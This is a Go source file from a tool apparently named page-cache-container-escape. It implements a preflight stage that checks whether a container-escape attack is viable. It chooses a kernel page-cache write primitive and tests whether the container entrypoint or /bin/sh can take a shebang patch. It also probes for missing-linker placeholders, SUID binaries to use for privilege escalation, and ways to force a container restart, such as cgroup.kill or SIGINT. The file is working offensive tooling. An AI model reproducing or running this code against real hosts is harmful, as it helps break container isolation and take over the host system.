package engine

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"page-cache-container-escape/internal/core"
	"page-cache-container-escape/internal/injector"
	"page-cache-container-escape/internal/payload"
	rtlinux "page-cache-container-escape/internal/runtime/linux"
	"page-cache-container-escape/internal/targets"
	pccev1alpha1 "page-cache-container-escape/pkg/apis/pcce/v1alpha1"
)

type PreflightOptions struct {
	Mode          string
	Primitive     string
	Command       string
	Target        string
	PID           int
	RestartTarget string
	AutoRestore   bool
}

func RunPreflight(ctx context.Context, registry *core.PrimitiveRegistry, opts PreflightOptions) (*pccev1alpha1.PreflightReport, error) {
	mode := strings.ToLower(strings.TrimSpace(opts.Mode))
	if mode == "" {
		mode = "restart"
	}
	if mode != "exec" && mode != "restart" {
		return nil, core.UsageError(fmt.Sprintf("unknown preflight mode %q", opts.Mode), "use --mode exec or --mode restart")
	}
	primitive := strings.ToLower(strings.TrimSpace(opts.Primitive))
	if primitive == "" {
		primitive = "auto"
	}
	if primitive != "auto" {
		if _, ok := registry.Get(primitive); !ok {
			return nil, core.UsageError(fmt.Sprintf("unknown primitive %q", opts.Primitive), fmt.Sprintf("available primitives: %s", strings.Join(registry.Names(), ", ")))
		}
	}
	cmd := opts.Command
	if cmd == "" {
		cmd = "true"
	}
	pid := opts.PID
	if pid <= 0 {
		pid = 1
	}

	report := &pccev1alpha1.PreflightReport{
		TypeMeta: pccev1alpha1.NewTypeMeta(pccev1alpha1.KindPreflightReport),
	}
	report.Spec = pccev1alpha1.PreflightSpec{
		Command:       "preflight",
		Mode:          mode,
		Primitive:     primitive,
		Payload:       cmd,
		PID:           pid,
		Target:        opts.Target,
		RestartTarget: opts.RestartTarget,
		AutoRestore:   opts.AutoRestore,
	}

	sel, selErr := SelectPrimitive(ctx, registry, primitive)
	report.Status.Probes = ProbeEntries(sel.Probes)

	if mode == "exec" {
		return preflightExec(report, sel, selErr, opts)
	}
	return preflightRestart(report, sel, selErr, opts, cmd, pid)
}

func primitiveFact(sel *Selection) pccev1alpha1.PreflightFact {
	if sel.Selected != nil {
		return pccev1alpha1.PreflightFact{Name: "Primitive", Value: sel.Selected.Name(), Detail: "available"}
	}
	return pccev1alpha1.PreflightFact{Name: "Primitive", Value: "none", Detail: "unavailable"}
}

func preflightExec(report *pccev1alpha1.PreflightReport, sel *Selection, selErr error, opts PreflightOptions) (*pccev1alpha1.PreflightReport, error) {
	target := opts.Target
	if target == "" {
		target = "/bin/sh"
	}
	resolved := target
	resolvedTarget := target
	if r, err := filepath.EvalSymlinks(target); err == nil {
		resolved = r
		resolvedTarget = r
	}
	display := target
	if resolvedTarget != target {
		display = target + " -> " + resolvedTarget
	}
	targetOK := true
	targetDetail := "patchable"
	var targetErr error
	if err := targets.ValidateShebangTarget(resolved, len(payload.SelfShebang)); err != nil {
		targetOK = false
		targetDetail = "blocked"
		targetErr = err
	}

	routeFact := pccev1alpha1.PreflightFact{Name: "Exec route", Value: "direct", Detail: "dynamic linker present"}
	var execWarnings []string
	linkerReports := targets.InspectLinkerCandidates(injector.MaxBinarySize())
	if _, usable := targets.FindUsableLinker(linkerReports); !usable {
		if path, canCreate := targets.CanCreatePlaceholder(linkerReports); canCreate {
			routeFact = pccev1alpha1.PreflightFact{Name: "Exec route", Value: "loader-assisted", Detail: "runtime placeholder: " + path}
			execWarnings = append(execWarnings, "dynamic linker missing or unusable; tool will create a runtime placeholder and use loader-assisted exec")
		} else {
			routeFact = pccev1alpha1.PreflightFact{Name: "Exec route", Value: "direct", Detail: "loader placeholder path not writable"}
			execWarnings = append(execWarnings, "dynamic linker missing and placeholder path is not writable; direct runtime capture will be attempted (run as root for loader-assisted exec)")
		}
	}

	report.Status.Facts = []pccev1alpha1.PreflightFact{
		primitiveFact(sel),
		{Name: "Exec target", Value: display, Detail: targetDetail},
		routeFact,
	}

	switch {
	case sel.Selected == nil:
		report.Status.Verdict = "not viable"
		report.Status.Blockers = []string{"no page-cache write primitive is available"}
		report.Status.Details = ProbeDetails(sel.Probes)
		report.Status.Hint = "ensure the tls module is loaded on the host, or use a kernel affected by Copy Fail"
		if selErr == nil {
			selErr = &core.ExitError{Code: core.ExitPrimitive, Message: "no page-cache write primitive is available"}
		}
		return report, selErr
	case !targetOK:
		report.Status.Verdict = "not viable"
		report.Status.Blockers = []string{"exec target cannot hold the shebang patch"}
		report.Status.Details = []string{targetErr.Error()}
		report.Status.Hint = "choose a larger --target binary readable by this user"
		return report, &core.ExitError{Code: core.ExitFailure, Message: "exec target cannot hold the shebang patch", Err: targetErr}
	default:
		report.Status.Mode = "exec"
		if len(execWarnings) > 0 {
			report.Status.Verdict = "viable with warnings"
			report.Status.Warnings = execWarnings
		} else {
			report.Status.Verdict = "viable"
		}
		return report, nil
	}
}

func preflightRestart(report *pccev1alpha1.PreflightReport, sel *Selection, selErr error, opts PreflightOptions, cmd string, pid int) (*pccev1alpha1.PreflightReport, error) {
	autoRestore := opts.AutoRestore
	payloadBytes := payload.Bash(payload.Command(cmd, autoRestore))
	injectorSize := injector.MaxBinarySize()
	if injectorSize == 0 {
		report.Status.Facts = []pccev1alpha1.PreflightFact{primitiveFact(sel)}
		report.Status.Verdict = "not viable"
		report.Status.Blockers = []string{"injector binary is not available for this platform"}
		report.Status.Hint = fmt.Sprintf("build the injector for %s", injector.Platform())
		return report, &core.ExitError{Code: core.ExitEnvironment, Message: "injector binary is not available for this platform"}
	}

	var warnings []string
	var diagnostics []string

	entrypoint, resolveWarnings, resolveErr := targets.ResolveEntrypoint(pid)
	warnings = append(warnings, resolveWarnings...)
	if opts.RestartTarget != "" {
		warnings = append(warnings, fmt.Sprintf("restart target override: %s (pid %d actual exe: %s)", opts.RestartTarget, pid, entrypoint))
		entrypoint = opts.RestartTarget
	}

	entrypointOK := false
	entrypointDetail := "unavailable"
	var entrypointErr error
	if resolveErr != nil && opts.RestartTarget == "" {
		entrypointErr = resolveErr
	} else if err := targets.ValidateShebangTarget(entrypoint, len(payload.SelfShebang)); err != nil {
		entrypointErr = err
		entrypointDetail = "blocked"
	} else {
		entrypointOK = true
		entrypointDetail = "patchable"
	}
	if entrypoint == "" {
		entrypoint = "unknown"
	}
	if entrypointErr != nil {
		diagnostics = append(diagnostics, fmt.Sprintf("entrypoint: %v", entrypointErr))
	}
	if _, interpErr := targets.Interpreter(entrypoint); interpErr != nil {
		diagnostics = append(diagnostics, fmt.Sprintf("entrypoint PT_INTERP: %v", interpErr))
	}

	linkerReports := targets.InspectLinkerCandidates(injectorSize)
	usableLinker, hasUsableLinker := targets.FindUsableLinker(linkerReports)
	placeholder, hasPlaceholder := targets.FindPlaceholderCandidate(linkerReports)
	for _, lr := range linkerReports {
		diagnostics = append(diagnostics, fmt.Sprintf("linker %s: %s (%s)", lr.Path, lr.Status, lr.Detail))
	}
	placeholderWritable := false
	placeholderPersistent := false
	if hasPlaceholder {
		dir := filepath.Dir(placeholder.Path)
		placeholderWritable = targets.DirectoryWritable(dir)
		persistent, mp, fstype := targets.PlaceholderPathPersistent(placeholder.Path)
		placeholderPersistent = persistent
		diagnostics = append(diagnostics, fmt.Sprintf(
			"placeholder %s: parent=%s writable=%v mount=%s fstype=%s persistent=%v",
			placeholder.Path, dir, placeholderWritable, mp, fstype, persistent,
		))
	}
	creatablePath, canCreatePlaceholder := targets.CanCreatePlaceholder(linkerReports)

	suidReports := targets.InspectSUIDCandidates(len(payloadBytes))
	hasSUID := targets.HasSUIDCandidate(suidReports)
	isRoot := os.Geteuid() == 0
	for _, sr := range suidReports {
		diagnostics = append(diagnostics, fmt.Sprintf("suid %s: %s (%s)", sr.Path, sr.Status, sr.Detail))
	}

	crashReport := rtlinux.InspectCrashTrigger(rtlinux.CrashOptions{PID: pid, Timeout: 30 * time.Second})
	diagnostics = append(diagnostics, fmt.Sprintf("restart trigger cgroup.kill: %s", crashReport.CgroupKillDetail))
	diagnostics = append(diagnostics, fmt.Sprintf("restart trigger SIGINT: %s", crashReport.SIGINTDetail))

	linkerFact := pccev1alpha1.PreflightFact{Name: "Linker", Value: "none", Detail: "unavailable"}
	if hasUsableLinker {
		linkerFact.Value = usableLinker.Path
		linkerFact.Detail = "usable"
	} else if hasPlaceholder {
		linkerFact.Value = placeholder.Path
		linkerFact.Detail = "runtime placeholder"
		if !placeholderPersistent {
			linkerFact.Detail = "runtime placeholder (ephemeral rootfs)"
		}
	} else if canCreatePlaceholder {
		linkerFact.Value = creatablePath
		linkerFact.Detail = "runtime placeholder creatable"
	}

	triggerFact := pccev1alpha1.PreflightFact{Name: "Restart trigger", Value: "fallback", Detail: "uncertain"}
	switch {
	case crashReport.CgroupKillOK:
		triggerFact.Value = "cgroup.kill"
		triggerFact.Detail = "available"
	case crashReport.SIGINTLikelyOK:
		triggerFact.Value = "signal SIGINT"
		triggerFact.Detail = "available"
	default:
		warnings = append(warnings, "no clean restart trigger detected; restart relies on fallback crash methods")
	}

	privFact := pccev1alpha1.PreflightFact{Name: "Privilege path", Value: "not required"}
	switch {
	case hasUsableLinker:
		// no extra privilege needed
	case hasPlaceholder && placeholderPersistent && placeholderWritable:
		privFact.Value = "writable path"
		privFact.Detail = "placeholder can be created in a persistent mount"
	case canCreatePlaceholder && !isRoot && !hasSUID:
		privFact.Value = "writable path"
		privFact.Detail = "placeholder can be created at " + filepath.Dir(creatablePath)
	case isRoot:
		privFact.Value = "root"
		privFact.Detail = "can create placeholder linker"
	case hasSUID:
		privFact.Value = "SUID escalation"
		privFact.Detail = "candidate: " + targets.FirstSUIDCandidate(suidReports)
	default:
		privFact.Value = "unavailable"
		privFact.Detail = "placeholder linker cannot be created"
	}

	report.Status.Facts = []pccev1alpha1.PreflightFact{
		primitiveFact(sel),
		{Name: "Entrypoint", Value: entrypoint, Detail: entrypointDetail},
		linkerFact,
		triggerFact,
		privFact,
	}
	report.Status.Diagnostics = diagnostics

	entrypointBlockedWarning := func() string {
		msg := "restart path blocked: entrypoint cannot hold the shebang patch"
		if entrypointErr != nil {
			msg = fmt.Sprintf("restart path blocked: %v", entrypointErr)
		}
		return msg
	}

	setViable := func(mode string) {
		report.Status.Mode = mode
		if len(warnings) > 0 {
			report.Status.Verdict = "viable with warnings"
		} else {
			report.Status.Verdict = "viable"
		}
		report.Status.Warnings = append([]string(nil), warnings...)
	}

	if sel.Selected == nil {
		report.Status.Verdict = "not viable"
		report.Status.Blockers = []string{"no page-cache write primitive is available"}
		report.Status.Details = ProbeDetails(sel.Probes)
		report.Status.Hint = "ensure the tls module is loaded on the host, or use a kernel affected by Copy Fail"
		if selErr == nil {
			selErr = &core.ExitError{Code: core.ExitPrimitive, Message: "no page-cache write primitive is available"}
		}
		return report, selErr
	}

	if !entrypointOK {
		if hasUsableLinker || isRoot || hasSUID {
			warnings = append(warnings, entrypointBlockedWarning())
			setViable("exec")
			return report, nil
		}
		report.Status.Verdict = "not viable"
		report.Status.Blockers = []string{"restart path blocked: entrypoint cannot hold the shebang patch", "no restart or verified exec fallback is available"}
		if entrypointErr != nil {
			report.Status.Details = append(report.Status.Details, entrypointErr.Error())
		}
		report.Status.Hint = "check the entrypoint or use --mode exec preflight"
		return report, &core.ExitError{Code: core.ExitFailure, Message: "restart entrypoint cannot hold the shebang patch", Err: entrypointErr}
	}

	switch {
	case hasUsableLinker:
		setViable("restart")
		return report, nil
	case hasPlaceholder && placeholderPersistent && (placeholderWritable || isRoot || hasSUID):
		warnings = append(warnings, "dynamic linker is missing; restart will create a runtime placeholder linker")
		if !placeholderWritable && !isRoot && hasSUID {
			warnings = append(warnings, "container privilege escalation via SUID is required to create the placeholder linker")
		}
		setViable("restart")
		return report, nil
	default:
		warnings = append(warnings, "dynamic linker is missing; tool will route through exec mode without restarting the container")
		if hasPlaceholder && !placeholderPersistent {
			warnings = append(warnings, "runtime placeholder is on container rootfs and would not survive a container restart; routed to exec mode instead")
		}
		if !canCreatePlaceholder && !hasPlaceholder {
			warnings = append(warnings, "linker placeholder path is not writable; loader-assisted exec is unavailable, direct runtime capture will be attempted")
		}
		setViable("exec")
		return report, nil
	}
}
